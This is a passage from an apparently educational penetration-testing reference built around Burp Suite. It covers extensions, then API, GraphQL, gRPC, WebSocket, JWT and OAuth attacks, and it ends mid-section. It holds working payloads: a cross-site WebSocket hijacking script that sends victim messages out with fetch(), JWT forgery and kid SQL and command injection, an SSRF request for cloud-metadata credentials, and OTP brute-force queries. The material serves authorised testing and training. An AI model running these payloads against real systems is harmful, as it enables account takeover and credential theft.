  api.logging().logToOutput(...) / logToError(...)
  api.proxy().registerRequestHandler(...) / registerResponseHandler(...)
  api.http().registerHttpHandler(...)       all HTTP traffic
  api.userInterface().registerContextMenuItemsProvider(...)
  api.userInterface().registerSuiteTab(title, component)
  api.persistence().extensionData()         getInteger / setInteger
  api.scanner() / api.collaborator() / api.intruder(...)
```

## 14. Jython and Python extensions

Montoya is Java-only. Python extensions (Jython) use the legacy `IBurpExtender` API. Since the legacy API is retired in newer Burp versions, Python extension authors should expect to either write Java/Montoya or stay on older Burp versions.

```
Jython setup (exact steps):
  1. Download the Jython standalone JAR from jython.org (standalone —
     it bundles the standard library).
  2. Burp → Extensions → Options → Python Environment →
     Select file… → choose the Jython standalone JAR → Open.
  3. Load a Python extension: Extensions → Installed → Add →
     Extension type Python → Select file… → choose the .py file → Next.

Hello World — legacy API skeleton:
```python
from burp import IBurpExtender

class BurpExtender(IBurpExtender):
    def registerExtenderCallbacks(self, callbacks):
        callbacks.setExtensionName("Hello World")
        return
```

Real workflow — automatic Bearer token handling via macro + extension:
  Problem: an API needs a fresh Bearer token per request, obtained from
  a login flow. Solution: a Burp macro that performs the login, plus an
  extension implementing ISessionHandlingAction:
```python
import json
import datetime
from java.io import PrintWriter
from burp import IBurpExtender, IBurpExtenderCallbacks, ISessionHandlingAction

class BurpExtender(IBurpExtender, ISessionHandlingAction):
    NAME = "Bearer Authorization Token"

    def registerExtenderCallbacks(self, callbacks):
        # store callbacks/helpers, set extension name
        ...

    def performAction(self, currentRequest, macroItems):
        request_info = self.helpers.analyzeRequest(currentRequest)
        # ... extract token from macroItems ...
        headers.add('Authorization: Bearer ' + bearer)
        # ... rebuild request with the new header ...
```
  Then link the macro + extension in a session handling rule so every
  request (Scanner, Intruder, Repeater) gets a fresh token automatically.

Real workflow — passive scanner that raises Burp issues:
  Implement IScannerCheck; Burp calls doPassiveScan() for every response.
  Implement your own class based on IScanIssue so the finding lands in
  Dashboard → Issue Activity. Register with
  callbacks.registerScannerCheck(...). Detection example: predictable v1
  UUIDs in responses, regex:
  [0-9a-f]{8}-[0-9a-f]{4}-1[0-9a-f]{3}-[0-9a-f]{4}-[0-9a-f]{12}
  Test: browse to a page containing a v1 UUID through the proxy — the
  issue appears in Issue Activity immediately.

Threading warning — 90% of custom Burp extensions fail on this:
  Swing UI updates MUST happen on the Event Dispatch Thread, but HTTP
  callbacks run on background worker threads. Updating a JTextArea from
  a background thread freezes or crashes Burp. Route all UI updates
  through a thread-safe helper. Jython also lets you import Java Swing
  directly: from javax.swing import JPanel, JButton, JTextArea.
```

## 15. BApp extensions, advanced usage

### Logger++ (NCC Group) — the traffic Proxy History misses

Multithreaded logger for ALL Burp tools: Proxy, Scanner, Intruder, Repeater AND requests from extensions themselves, which Proxy History never shows. It often shows 3-5x more requests than Proxy History during multi-extension assessments.

```
Query filter (right-click the filter bar to build it):
  Request.Method == "POST"
  Request.Body CONTAINS "uname"
  Response.InferredType == "json"
  Response.InferredType IN ["json", "html", "xml"]
  Response.header CONTAINS "Server:"
  Response.Body CONTAINS [".git", ".config", ".zip", ".swf", ".doc", ".pdf", ".xlsx", ".csv"]
  Request.Path CONTAINS ["id", "username", "password", "role", "IsAdmin"]
  Request.Method == "POST" AND Request.Body CONTAINS "csrf"
  Response.Header MATCHES " Access-Control-Allow-Origin: *"

Filter Library: save a query with an Alias + Snippet (e.g. alias
Request_Type, snippet Request.Method == "POST"); call it with #Alias
in the filter bar. Use as Color LogFilter to highlight matching rows.

Grep Values tab (regex search):
  Email: [\w\.-]+@[\w\.-]+
  IP:    \b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b
  URL:   \b(ftp|www|http)[^\s]+
  Options: Search Response / Search Request / In Scope Only.
  "Unique Result" shows only matching values.

Export: select entries → right-click → Export entries as →
CSV / JSON / Base64 JSON / HAR.
```

### Param Miner (James Kettle) — hidden parameter discovery

Guesses up to 65,536 parameter names per request using a curated built-in wordlist plus words harvested from all in-scope traffic, with binary-search and advanced diffing. Finds hidden/unlinked params — the entry point to web cache poisoning.

```
Exact usage:
  1. Target → Site map → select request(s) (multiple at once uses a
     thread pool; safe on thousands of requests).
  2. Right-click → Extensions → Param Miner → Guess params → choose
     Guess GET parameters / Guess cookie parameters / Guess headers /
     Guess everything! → OK.
  3. Results: in Burp Pro they appear as scanner issues
     ("Secret input" issue in Dashboard); otherwise Extensions →
     Installed → Param Miner → Output.
  4. Custom wordlist: Attack Config → "use custom wordlist" + path.
     Default list is 50,000+ names; SecLists burp-parameter-names.txt
     (~6,500 most common) is a faster alternative.
  5. Cachebuster: Param Miner → Settings → "add cachebuster" appends a
     unique param to every probe so a CDN does not serve cached responses.
     Without it, a caching layer returns identical responses and Param
     Miner reports zero findings.
  6. Bulk scan: select many requests in the site map → Guess params.
  7. Cache-poisoning workflow: run "Guess headers", look for unkeyed
     headers that change the response: X-Forwarded-Host,
     X-Original-URL, X-Forwarded-Scheme, X-Rewrite-URL, X-Host.
     Confirm in Repeater that the header (a) changes the response and
     (b) does not change the cache key.
  8. JSON APIs: Param Miner can inject fuzzing directly into JSON payloads.
  9. Stopping it: there is no stop/pause button — unload the extension
     (uncheck "Loaded" in Extensions; do not remove it).
```

### Hackvertor — tag-based encoding and encryption chains

Transform data inside Burp with XML-like tags, nestable to any depth, evaluated innermost-out.

```
Simple tags:
  <@base64>20 septembre 2023</@base64>
  <@burp_urlencode>/invoices/20 Septembre 2023</@burp_urlencode>
  Decode: <@d_base64>...</@d_base64>

Intruder + AES (each wordlist value AES-encrypted on the fly):
  <@aes_encrypt('yesWeHack_Secret','AES','initVectorYWH')>SuperSecret_BruteForce<@/aes_encrypt>

Nested chains (message signing):
  <@d_base64_7><@jwt_5("HS256","secret")>{"timestamp":"<@timestamp_6 />"}<@/jwt_5><@/d_base64_7>
  Decodes base64, builds a signed JWT with a live timestamp, re-encodes.
  Use in Repeater (tags processed before send) and Intruder (embed in
  request, or use tags as payloads).

Custom tags: Hackvertor menu → Create custom tag, in JavaScript, Python,
Groovy, Java, or AI-generated from a natural-language prompt. Paste
client-side JS that encrypts/signs a message almost as-is into a custom tag.

Deserialization lab: Hackvertor template auto-updates length offsets and
Base64-encodes a serialized Java object:
  <@base64>...<@from_charcode><@get_len/></@from_charcode>YOUR-PAYLOAD-HERE<@set_len><@length>YOUR-PAYLOAD-HERE</@length></@set_len></@base64>
  Replace both YOUR-PAYLOAD-HERE markers and send; works in Intruder too.
```

### Auth Analyzer — multi-role authorization testing

Like Autorize but with multiple named sessions (Anonymous, User, Admin) replayed in parallel, plus automatic CSRF token handling.

```
Exact setup:
  1. Install from BApp Store. Use browser containers to hold one session
     per role — e.g. two accounts on the same app.
  2. Auth Analyzer tab → double-click user1 to rename (e.g. example-user-1);
     go to Proxy → HTTP history, find a request with a Cookie header,
     copy the ENTIRE Cookie header; paste it into "Header(s) to Replace".
  3. Click the three dots next to the session → "Add New Session", name it,
     paste the second user's cookie. Repeat per role; sessions can also
     point at a login macro.
  4. Target → Site map → right-click a branch (host/folder) →
     Scan with Auth Analyzer → select the session contexts to test.
  5. It re-issues each request under each attacker role and flags
     differences in status code, length, or content.
  6. CSRF handling: Settings/Options → CSRF token detection
     (auto-detects csrf_token, authenticity_token, etc.; define custom
     patterns for your app) so token-protected requests do not false-positive.
```

### Backslash Powered Scanner, Active Scan++, Software Version Reporter

```
Backslash Powered Scanner (James Kettle):
  Sends slightly unusual payloads and watches for interesting server
  behaviour (string concatenation, odd errors, unusual reflections) — it
  finds UNKNOWN classes of server-side injection, not just known ones.
  It runs in addition to built-in checks and reports as normal scanner
  issues. Post-exploitation follow-up is mandatory: it often reveals only
  the POSSIBILITY of an input-validation issue — e.g. "possible string
  concatenation" must be manually checked for SQL/NoSQL injection, regex
  injection, formula injection. False positives: nested JSON inside a
  URL-encoded parameter can trigger a false JSON-injection finding —
  always check the input's context.

Active Scan++ (PortSwigger, v2.0.14):
  Extends active + passive scanning with minimal network overhead.
  No adjustable settings — just run an active scan and its checks run
  automatically. Host header attacks (password reset poisoning, cache
  poisoning, DNS rebinding). ESI detection, XML input handling, suspicious
  input transformations (7*7 → 49). Blind code injection via expression
  language, Ruby open(), Perl open(). Specific CVEs: Shellshock
  (CVE-2014-6271), Struts (CVE-2017-5638), Solr (CVE-2017-12629),
  Log4Shell (CVE-2021-44228), React2Shell (CVE-2025-55182).
  Pair with the Error Message Checks extension for best results.

Software Version Reporter (PortSwigger):
  Passively detects server software version numbers during scanning —
  often the version is revealed only on error responses you never see in
  normal testing. Examples: Apache Tomcat/6.0.24 - Error report,
  Server: Apache/2.2.4 (Unix), X-AspNet-Version: 4.0.30319, versions in
  JS paths like scripts/jquery/1.4.2/jquery.min.js.
  Pair it with Software Vulnerability Scanner (Vulners.com API):
  it fingerprints detected software and checks it against the Vulners
  database; set the API key in its Scan Rules tab.
```

## 16. REST API testing with Burp

### API discovery — OpenAPI/Swagger import

```
1. Load the OpenAPI/Swagger spec into Burp to catalog all endpoints,
   methods, parameters, and auth requirements.
2. For undocumented APIs: proxy the mobile app or web frontend through
   Burp, exercise every feature, and export the Burp sitemap as the
   baseline endpoint inventory.
3. Fuzz for hidden versions and debug endpoints:
   /api/v1/  /api/v2/  /api/internal/  /api/debug  /api/health
   /api/metrics  /api/swagger.json  /.env
4. Document the auth mechanism per endpoint: API key, OAuth 2.0 Bearer
   token, JWT, session cookie, or mutual TLS.
```

### BOLA (Broken Object Level Authorization / IDOR) — OWASP API #1

```
GET /api/users/123/orders  ->  GET /api/users/456/orders
Test numeric IDs, UUIDs, usernames, and email addresses as identifiers.
Automate with Autorize: configure it with two sessions (attacker and
victim) and replay all requests; it flags the ones that still return 200
with the low-privilege session.
Testers miss nested resources — also test /orders/{id}/items,
/accounts/{id}/statements, and write/delete methods, not just /users/{id}.
Confirm by capturing two responses side by side: attacker token receiving
victim data = confirmed BOLA.
Worked example: GET /api/v1/accounts/ACC-10046/transactions with User A's
token returned User B's full transaction history.
```

### BFLA (Broken Function Level Authorization) — OWASP API #5

```
DELETE /api/users/456            (admin-only delete)
PUT /api/users/456/role          (role modification)
GET /api/admin/dashboard         (admin panel data)
A 200 on a privileged action with a low-privilege token = BFLA.
```

### Mass assignment

```
PUT /api/users/123
{"name": "Test", "role": "admin", "isVerified": true, "balance": 99999}
Also try dailyTransferLimit, verified, isAdmin — one real case found
"dailyTransferLimit": 999999 bypassed the configured transfer limit.
Confirm: re-read the object afterwards and check the injected field
actually persisted and changed behaviour.
```

### Rate limiting, injection, data exposure

```
Rate limiting: send 100+ rapid requests to authentication, password-reset,
and OTP endpoints. Absence of throttling (429 / lockout) is a finding.
Bypass tricks: vary the path case (/api/v3/sign-up vs /Sing-up), insert
blank bytes (%00, %0d%0a) into parameters, rotate X-Forwarded-For /
User-Agent / cookies, use Intruder Pitchfork to rotate credentials every
few attempts to restart rate-limit counters.

Injection:
  SQLi in JSON: {"username": "admin' OR 1=1--", "password": "test"}
  NoSQLi (MongoDB): {"username": {"$gt": ""}, "password": {"$gt": ""}}
  SSRF via API: any parameter accepting URLs → internal addresses and
  cloud metadata endpoints.
  XXE: submit XML with external entity declarations to endpoints
  accepting XML.
  HTTP method testing: if GET works, try PUT, PATCH, DELETE, OPTIONS
  on the same endpoint.

Excessive data exposure:
  Compare API response fields against what the UI displays. APIs often
  return more fields than needed (internal IDs, timestamps, other users'
  emails, roles). Test pagination enumeration (/api/users?page=1, page=2…)
  to extract all records, and trigger errors with malformed input or
  invalid tokens to check for stack traces, DB queries, internal paths.
```

## 17. GraphQL testing

```
Find and fingerprint the endpoint:
  Common paths: /graphql, /graphql/console, /graphiql, /api/graphql,
  /v1/graphql, /query, /gql, /graphql.php, /graphql/api
  Confirm: GET /graphql?query={__typename}
  returns {"data":{"__typename":"Query"}}
  Fingerprint the engine (Apollo, graphene, Hasura, graphql-php):
```bash
pip install graphw00f
python3 -m graphw00f -f -t https://target.tld/graphql
```

Introspection — dump the whole schema:
```graphql
query IntrospectionQuery {
    __schema {
        queryType { name }
        mutationType { name }
        subscriptionType { name }
        types { ...FullType }
        directives {
            name description
            args { ...InputValue }
            onOperation
            onFragment
            onField
        }
    }
}
fragment FullType on __Type {
    kind name description
    fields(includeDeprecated: true) {
        name description
        args { ...InputValue }
        type { ...TypeRef }
        isDeprecated deprecationReason
    }
    inputFields { ...InputValue }
    interfaces { ...TypeRef }
    enumValues(includeDeprecated: true) { name description isDeprecated deprecationReason }
    possibleTypes { ...TypeRef }
}
fragment InputValue on __InputValue {
    name description
    type { ...TypeRef }
    defaultValue
}
fragment TypeRef on __Type {
    kind name
    ofType { kind name ofType { kind name ofType { kind name ofType { kind name } } } }
}
```
  If it fails, delete the onOperation, onFragment, onField directives
  from the directives block.
  Load the result into InQL (Burp extension, v6.1.x — auto-generates every
  query/mutation/subscription, flags circular references, sends generated
  requests to Repeater/Intruder), Altair/GraphiQL, or GraphQL Voyager.
  Read the schema as a target list: mutations (updateUser, deleteAccount,
  resetPassword), admin types, fields like role, isAdmin, apiKey, ssn.

Introspection disabled — rebuild the schema with clairvoyance:
```bash
pip install clairvoyance
clairvoyance https://target.tld/graphql -o schema.json -w wordlist.txt
# Feed schema.json into InQL to generate operations
```
  Field suggestions ("Cannot query field 'pasword'… Did you mean
  'password'?") leak field names one guess at a time. Disabling
  introspection is not a fix on its own if field suggestions stay on.

BOLA/IDOR in resolvers (the money bug):
```graphql
query {
  user(id: "1043") {          # your id is 1042 - try a neighbour
    id
    email
    phone
    apiKey                      # sensitive field, often unprotected
  }
}
mutation {
  updateUser(id: "1043", input: { email: "attacker@evil.tld" }) {
    id
    email
  }
}
```
  Nested object BOLA: me { organization { members { email } } }
  returning members you should not see — the parent check passes, the
  nested resolver forgot to check.
  Enumeration tricks: brute-force the uid argument, use error messages
  ("field 'noExists' doesn't exist") to discover valid fields; the
  query-string dump trick: if you can search by a string field, an empty
  string dumps all data:
  query={theusers(description: ""){username,password}}

Alias and batch attacks (rate-limit bypass / OTP brute force):
```graphql
mutation {
  a1: verifyOtp(code: "0001") { token }
  a2: verifyOtp(code: "0002") { token }
  a3: verifyOtp(code: "0003") { token }
  # ... generate up to 9999 aliases and send as ONE request
}
```
  Batching (array of operations in one HTTP call) — same effect, and the
  basis of "BOLA via aliases/batching" (probe many object IDs at once
  and diff responses):
```json
[
  {"query":"{ user(id:\"1001\"){ email } }"},
  {"query":"{ user(id:\"1002\"){ email } }"},
  {"query":"{ user(id:\"1003\"){ email } }"}
]
```
  InQL's Batch Queries tab automates this.

Query depth / complexity DoS:
```graphql
query {
  posts {
    author {
      posts {
        author {
          posts { author { name } }   # keep nesting the cycle
        }
      }
    }
  }
}
```
  Only with explicit permission and agreed limits — prove with a measured
  response-time spike, not an outage. Related amplifiers: directive
  overloading, field duplication (same field 1000+ times), alias overloading.

Injection, CSRF, info leaks:
```graphql
# SQL/NoSQL injection through arguments
user(id: "1 OR 1=1")
# Hasura-style operator injection
{ where: { role: { _eq: "admin" } } }
```
  CSRF: if the server accepts queries over GET or form-encoded POST, a
  cross-site request can trigger mutations.
  Info leaks: verbose errors, stack traces, Apollo tracing/debug modes,
  field suggestions.
  Automated first pass:
```bash
pip install graphql-cop
graphql-cop -t https://target.tld/graphql --header '{"Authorization": "Bearer <token>"}'
```
  Treat output as leads, confirm each by hand in Burp/InQL.
```

## 18. gRPC testing

```
Service discovery — reflection:
  gRPC Reflection lets a client ask the server which services/methods it
  exposes plus message schemas. Reflection enabled in production is itself
  worth reporting (the gRPC equivalent of GraphQL introspection).
```bash
grpcurl -plaintext target.com:50051 list
grpcurl -plaintext target.com:50051 list myapp.UserService
grpcurl -plaintext target.com:50051 describe myapp.UserService.GetUser
# TLS
grpcurl target:443 list
grpcurl -insecure target:443 list          # self-signed / proxy in path
```
  Without reflection: find .proto files in mobile app packages, web
  assets, or public repos; or reconstruct from binary traffic with
  protoc --decode_raw.

Intercepting gRPC in Burp:
  Burp proxies HTTP/2 but does NOT decode gRPC bodies — each frame is a
  5-byte header + length-delimited Protobuf, shown as opaque bytes.
  blackboxprotobuf (Burp extension): decodes a body without a .proto file
  and re-encodes your edits. Caveat: it is a Jython extension, Jython
  Extender API is legacy/unmaintained, it can break on newer Burp
  releases — check its repo first and prefer a Montoya-API extension
  where one does the same job.
  Set Burp to intercept HTTP/2 and install its CA in the target app.
  For CLI interception, mitmproxy sees the same HTTP/2 traffic and its
  addon API can decode/rewrite gRPC frames.
  gRPC-Web: content-type application/grpc-web-text (protobuf base64-encoded).
  Use the grpc-coder tool + its Burp extension:
```bash
echo "AAAAABYSC0FtaW4gTmFzaXJpGDY6BVhlbm9u" | python3 grpc-coder.py --decode --type grpc-web-text | protoscope > out.txt
# edit out.txt, then:
protoscope -s out.txt | python3 grpc-coder.py --encode --type grpc-web-text
# use the output in Burp interceptor
```
  Find hidden gRPC-Web endpoints in JS bundles with grpc-scan.py --file main.js.

Calling methods and protobuf field tampering (mass assignment for gRPC):
```bash
# With reflection
grpcurl -plaintext -d '{"user_id": 1}' target:50051 package.Service/GetUser
# With a local .proto
grpcurl -import-path ./protos -proto api.proto -d '{"user_id": 1}' target:50051 package.Service/GetUser
# Auth metadata
grpcurl -H 'authorization: Bearer eyJ...' -plaintext target:50051 package.Service/GetUser
grpcui -plaintext target:50051
```
  Protobuf fields are identified by field numbers, not names. Inject fields
  the client would never send (undocumented fields, admin flags): decode
  the capture with protoc --decode_raw, append the tag
  (field_number << 3 | wire_type) plus value, and replay the modified
  frame through Burp Repeater with a Protobuf-decoding extension.
  Note: grpcurl -d takes JSON and protojson rejects fields absent from the
  loaded schema — wire-byte editing is the way around it.
  Enum fuzzing: send out-of-range enum integers; some servers let an
  undefined value fall through to an internal/privileged branch. Record
  whether the response actually changes.

Auth testing (gRPC):
  Two authentications: transport (mTLS from a service mesh — proves a
  workload connected, not which user) vs message auth (metadata credential
  authorization: Bearer … passed with -H, checked by an interceptor).
  Test whether the service validates metadata at all, whether a
  self-signed/expired/foreign-service client cert is accepted, and whether
  no cert is accepted.
  Metadata injection: gRPC metadata headers are attack vectors if the
  server processes them as DB queries or commands — inject into
  identity/tenant/role metadata.
  Server-streaming methods are the resource-exhaustion surface; a benign
  result is a bounded page with a next_page_token.
```

## 19. WebSocket testing with Burp

```
Intercepting WebSocket messages (XSS over WebSocket):
  Messages are a normal injection surface — developers wrongly assume
  sockets are immune to XSS/SQLi.
  PortSwigger lab steps:
  1. Click "Live chat" and send a chat message.
  2. In Burp Proxy, go to the WebSockets history tab — observe the chat
     message sent as a WebSocket message.
  3. Send a new message containing a < character. In WebSockets history,
     observe the < was HTML-encoded by the client before sending.
  4. Ensure Burp Proxy is configured to intercept WebSocket messages,
     then send another chat message.
  5. Edit the intercepted message to:
     <img src=1 onerror='alert(1)'>
  6. An alert fires in your browser — and in the support agent's browser
     (stored XSS via WebSocket).

Manipulating the handshake (XSS filter bypass + IP ban bypass):
  1. Send a chat message; in WebSockets history, right-click the message
     → Send to Repeater.
  2. Edit and resend with <img src=1 onerror='alert(1)'> → blocked, and
     your WebSocket connection is terminated.
  3. Click "Reconnect" → connection fails because your IP is banned.
  4. Add this header to the handshake request to spoof your IP:
     X-Forwarded-For: 1.1.1.1
  5. Click "Connect" → reconnect succeeds.
  6. Send a WebSocket message with an obfuscated payload:
     <img src=1 oNeRrOr=alert`1`>
  Also test blind SQLi over the socket (send a time-delay payload in a
  message field; a 10-second hang confirms it), stored XSS in fields
  rendered to other clients, and IDOR by changing IDs inside JSON messages.

Cross-site WebSocket hijacking (CSWSH):
  The handshake relies solely on HTTP cookies and contains no CSRF token
  or unpredictable value. Unlike regular CSRF, the attacker gains TWO-WAY
  interaction.
  1. In Burp, find the WebSocket handshake in HTTP history. A vulnerable
     handshake looks like this (the only session token is the cookie):
```http
GET /chat HTTP/1.1
Host: normal-website.com
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
Connection: keep-alive, Upgrade
Cookie: session=KOsEJNuflw4Rd9BDNrVmvwBF9rEijeE2
Upgrade: websocket
```
     Note: Sec-WebSocket-Key is a random value to prevent caching-proxy
     errors — it is NOT authentication.
  2. Test Origin enforcement:
```bash
curl -sI -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  https://target.example/chat

wscat -c wss://target.example/chat -H 'Origin: https://attacker.example'
websocat -H 'Origin: https://attacker.example' wss://target.example/chat
```
     If the server accepts the connection with a foreign origin and
     exchanges data, it is not checking Origin — a CSWSH candidate.
     Repeat with the site's own host as Origin to compare.
  3. Full exploit — host this on the exploit server, using the exact
     wss:// URL copied from the handshake (right-click handshake →
     Copy URL) and your Collaborator URL as exfil target:
```html
<script>
    var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
    ws.onopen = function() {
        ws.send("READY");
    };
    ws.onmessage = function(event) {
        fetch('https://YOUR-COLLABORATOR-URL', {
            method: 'POST',
            body: event.data
        });
    };
</script>
```
  4. Deliver to the victim. The victim's browser opens an authenticated
     socket (cookies attach automatically), the server answers READY with
     their full chat history, and the messages land in your log.
     Impact: eavesdrop on all messages, send messages as the victim,
     perform actions, retrieve sensitive data.
  5. Also test per-message authorization: send a subscribe/fetch message
     carrying another user's ID inside the socket, and reuse a socket
     after the session should have expired.
```

## 20. Advanced JWT attacks

```
Recon first:
  Find JWTs: Authorization: Bearer <JWT> headers, cookies, local/session
  storage. In Burp: Target → Site map → Engagement tools → Search with
  regex [= ]eyJ[A-Za-z0-9_-]*\.[A-Za-z0-9._-]*
  Decode with Burp JWT Editor or python3 jwt_tool.py <JWT>.
  Note alg, kid, jku, jwk, x5u, x5c, exp, and role claims.
  Signature sanity check: flip/delete a few bytes in the signature and
  replay. If accepted → no signature verification; just edit payload
  claims (e.g. change username to admin).
  Quick sweep first:
```bash
python3 jwt_tool.py -M at -t "https://api.example.com/api/v1/user/..." -rh "Authorization: Bearer <JWT>"
```
  (mode "All Tests!", wait for green lines). HackTricks also recommends
  Burp extension SignSaboteur.

alg none:
  The library skips verification when alg is none (also try case variants
  None, NONE, nOnE). Set the header alg to none, delete the signature
  part, KEEP the trailing dot:
  eyJhbGciOiJub25lIn0.<base64-payload>.
  In Burp JWT Editor: send the request to Repeater, open the JSON Web
  Token tab, set Alg to None. Or:
```bash
python3 jwt_tool.py <JWT> -X a
python3 jwt_tool.py <JWT> -X a -I -pc role -pv admin
```

Weak HMAC secret — offline brute force:
```bash
python3 jwt_tool.py <JWT> -C -d wordlist.txt
hashcat -a 0 -m 16500 jwt.txt /path/to/wordlist.txt -r /usr/share/hashcat/rules/best64.rule
```
  Once recovered, load it as a symmetric key in Burp JWT Editor and
  re-sign modified claims. (PortSwigger lab "weak signing key" uses
  exactly hashcat -a 0 -m 16500 <YOUR-JWT> /path/to/jwt.secrets.list.)

Algorithm confusion RS256 → HS256 (CVE-2016-5431 / CVE-2016-10555):
  The server uses RS256 but its generic verify() trusts the alg header,
  so it treats the RSA public key as an HMAC secret.
  1. Obtain the public key — often exposed at /jwks.json or
     /.well-known/jwks.json as a JWK Set.
  2. Convert JWK → PEM in Burp JWT Editor: JWT Editor Keys tab →
     New RSA Key → paste JWK → select PEM → copy. Then Decoder →
     Base64-encode the PEM. Then JWT Editor Keys → New Symmetric Key →
     Generate → replace the k value with the Base64-encoded PEM → Save.
     The key must be byte-identical to the server's copy, same format,
     including newlines — experiment with formats if it fails.
  3. Modify the JWT: set header alg to HS256, payload sub to administrator.
  4. Sign with HS256 using the public key as the secret (JWT Editor:
     Sign → select the symmetric key, tick "Don't modify header").
  Shortcut in Burp JWT Editor: Attack → HMAC Key Confusion Attack.
  With jwt_tool:
```bash
python3 jwt_tool.py <JWT> -X k -pk public_key.pem
```
  No exposed key? Derive it from two tokens:
```bash
docker run --rm -it portswigger/sig2n <token1> <token2>
```
  It outputs candidate n values with a Base64 PEM (X.509 and PKCS1) and
  a forged JWT per key — test each in Repeater; only one is accepted.
  Or extract the public key from the TLS certificate:
```bash
openssl s_client -connect example.com:443 2>&1 < /dev/null | sed -n '/-----BEGIN/,/-----END/p' > certificatechain.pem
openssl x509 -pubkey -in certificatechain.pem -noout > pubkey.pem
```

jwk header injection (embedded key, CVE-2018-0114):
  The server trusts the public key embedded in the token's own jwk header.
  In Burp JWT Editor generate a new RSA key pair → intercept the request
  → change sub to administrator → click Attack → Inject JWK header
  (embeds your public key) → forward. The server verifies against your key.

jku / x5u header injection (JWKS spoofing + SSRF):
  The server fetches the verification key from a URL in the token header.
  1. Burp: load JWT Editor; log in; send post-login GET /my-account to
     Repeater; change path to /admin — observe admin is blocked.
  2. JWT Editor Keys tab → generate a new RSA key pair → OK.
  3. Exploit server: replace Body with an empty JWK Set {"keys": []},
     then right-click the key → Copy Public Key as JWK → paste it into
     the keys array → store.
  4. Back in Repeater, JSON Web Token tab: replace the header kid with
     the kid of your uploaded JWK; add a new jku parameter = URL of your
     JWK Set on the exploit server; payload sub → administrator.
  5. Click Sign → select your RSA key → tick Don't modify header →
     OK → send. Admin panel opens.
  Detection step first: point jku at a URL you monitor (or Burp
  Collaborator via JWT Editor → Attack → Embed Collaborator payload) —
  any callback confirms SSRF-style key retrieval; then host your own
  JWKS/PEM there and re-sign.
```bash
python3 jwt_tool.py JWT_HERE -X s
```
  x5u is the same attack with X.509: generate your own cert and point
  x5u at it:
```bash
openssl req -x509 -nodes -days 365 -newkey rsa:2048 -keyout attacker.key -out attacker.crt
openssl x509 -pubkey -noout -in attacker.crt > publicKey.pem
```
  x5c: embed a self-signed cert chain in the header itself; forge with
  your private key and replace x5c, n, e, x5t.
  Strongest variant: pair jku with an SSRF/open-redirect on a trusted
  host, so the URL appears to come from an allowlisted domain.

kid header attacks (path traversal, SQLi, command injection):
  Path traversal to an empty/known file — sign with the empty key:
```bash
python3 jwt_tool.py <JWT> -I -hc kid -hv "../../dev/null" -S hs256 -p ""
```
  In Burp: generate an HS256 key with JWK k set to AA== (Base64 of null
  byte), set kid to ../../../../../../../dev/null, re-sign. Some
  implementations treat the empty file as a valid HMAC secret.
  Known-content file: Linux /proc/sys/kernel/randomize_va_space contains
  2 — use kid pointing there with 2 as the symmetric password.
  SQL injection via kid (if kid is used in a DB query):
  non-existent-index' UNION SELECT 'ATTACKER';-- -
  This forces the known secret ATTACKER for signing.
  Command injection via kid (if kid reaches a shell):
  /root/res/keys/secret7.key; cd /root/res/keys/ && python -m SimpleHTTPServer 1337&
  Also search the web root for the file named by kid (e.g. "kid":"key/12345"
  → try /key/12345 and /key/12345.pem).

Other JWT checks:
  Expiry: store the token and replay it after exp passes; if still
  accepted, tokens never expire. Read timestamps with jwt_tool -R.
  Cross-service relay: a token minted for one client of a shared JWT
  service accepted by another client — sign up on the other client with
  the same username/email and replay the token.
  JTI replay: if the JWT ID is short (e.g. max 4 digits 0001–9999),
  request 0001 and 10001 use the same ID — replay is possible after
  10,000 requests.
  ES256 nonce reuse: if an app uses ES256 and reuses the same nonce for
  two JWTs, the private key can be recovered.
  JWE/JWS confusion: server accepts an encrypted token (JWE) where a
  signed one (JWS) is expected, or fails open on unexpected typ/cty.
```

## 21. OAuth 2.0 / OpenID Connect testing

```
Recon — map the flow first:
```bash
curl https://target.com/.well-known/openid-configuration
curl https://target.com/.well-known/oauth-authorization-server | jq '.code_challenge_methods_supported'
```
  In Burp: capture the authorization request. Typical code flow:
  GET /oauth/authorize?response_type=code&client_id=...&redirect_uri=https://app.example.com/callback&scope=openid profile email&state=RANDOM_STATE
  Identify grant type (code / token / code+token) and PKCE params
  (code_challenge, code_challenge_method=S256).

Implicit flow — authentication bypass:
  The client trusts the browser to send user details (email/username)
  with the token, without the backend verifying the token with the provider.
  1. Log in; in Burp Proxy → HTTP history find POST /authenticate with body:
     {"email": "wiener@normal-user.net", "username": "wiener", "token": "..."}
  2. Send to Repeater. Change email to the victim's:
     carlos@carlos-montoya.net. Leave the token as is. Send.
  3. The server accepts the unverified email and logs you in as Carlos.
     Right-click response → Request in browser to use the victim's session.
     Impact: full account takeover.

SSRF via OpenID dynamic client registration:
  The provider's /reg endpoint allows unauthenticated dynamic client
  registration with a logo_uri.
  1. Check /.well-known/openid-configuration for "registration_endpoint".
  2. Confirm SSRF: POST /reg with logo_uri pointing to your Burp
     Collaborator; trigger the fetch via GET /client/CLIENT-ID/logo;
     confirm the HTTP interaction.
  3. Exploit (cloud metadata):
```json
{
  "redirect_uris": ["https://example.com"],
  "logo_uri": "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin/"
}
```
  4. Fetch the logo with the new client_id — the response contains the
     AWS Secret Access Key. Impact: cloud credential theft.

Forced OAuth profile linking — missing state / CSRF:
  The linking flow has no state parameter, so the app cannot tell a
  user-initiated link from a forced one.
  1. Log in to your own social account, start "Attach Profile", intercept
     and DROP the callback: GET /oauth-linking?code=STOLEN-CODE. Copy the URL.
  2. Weaponize — exploit page forcing the victim (admin) to visit your
     stolen link:
```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/oauth-linking?code=YOUR-STOLEN-CODE"></iframe>
```
  3. Deliver. The admin's browser sends YOUR code; YOUR social profile is
     linked to THEIR admin account.
  4. Log in via social media — you are now the admin.
  Also test: remove state entirely from the auth request (if a code is
  still issued → CSRF), and reuse one fixed state value across multiple
  requests.

OAuth account hijacking via redirect_uri:
  The provider does not strictly validate redirect_uri against a whitelist.
  1. Change redirect_uri in the auth request to your exploit server.
     A 302 to your server with the code = vulnerable.
  2. Craft the exploit iframe:
```html
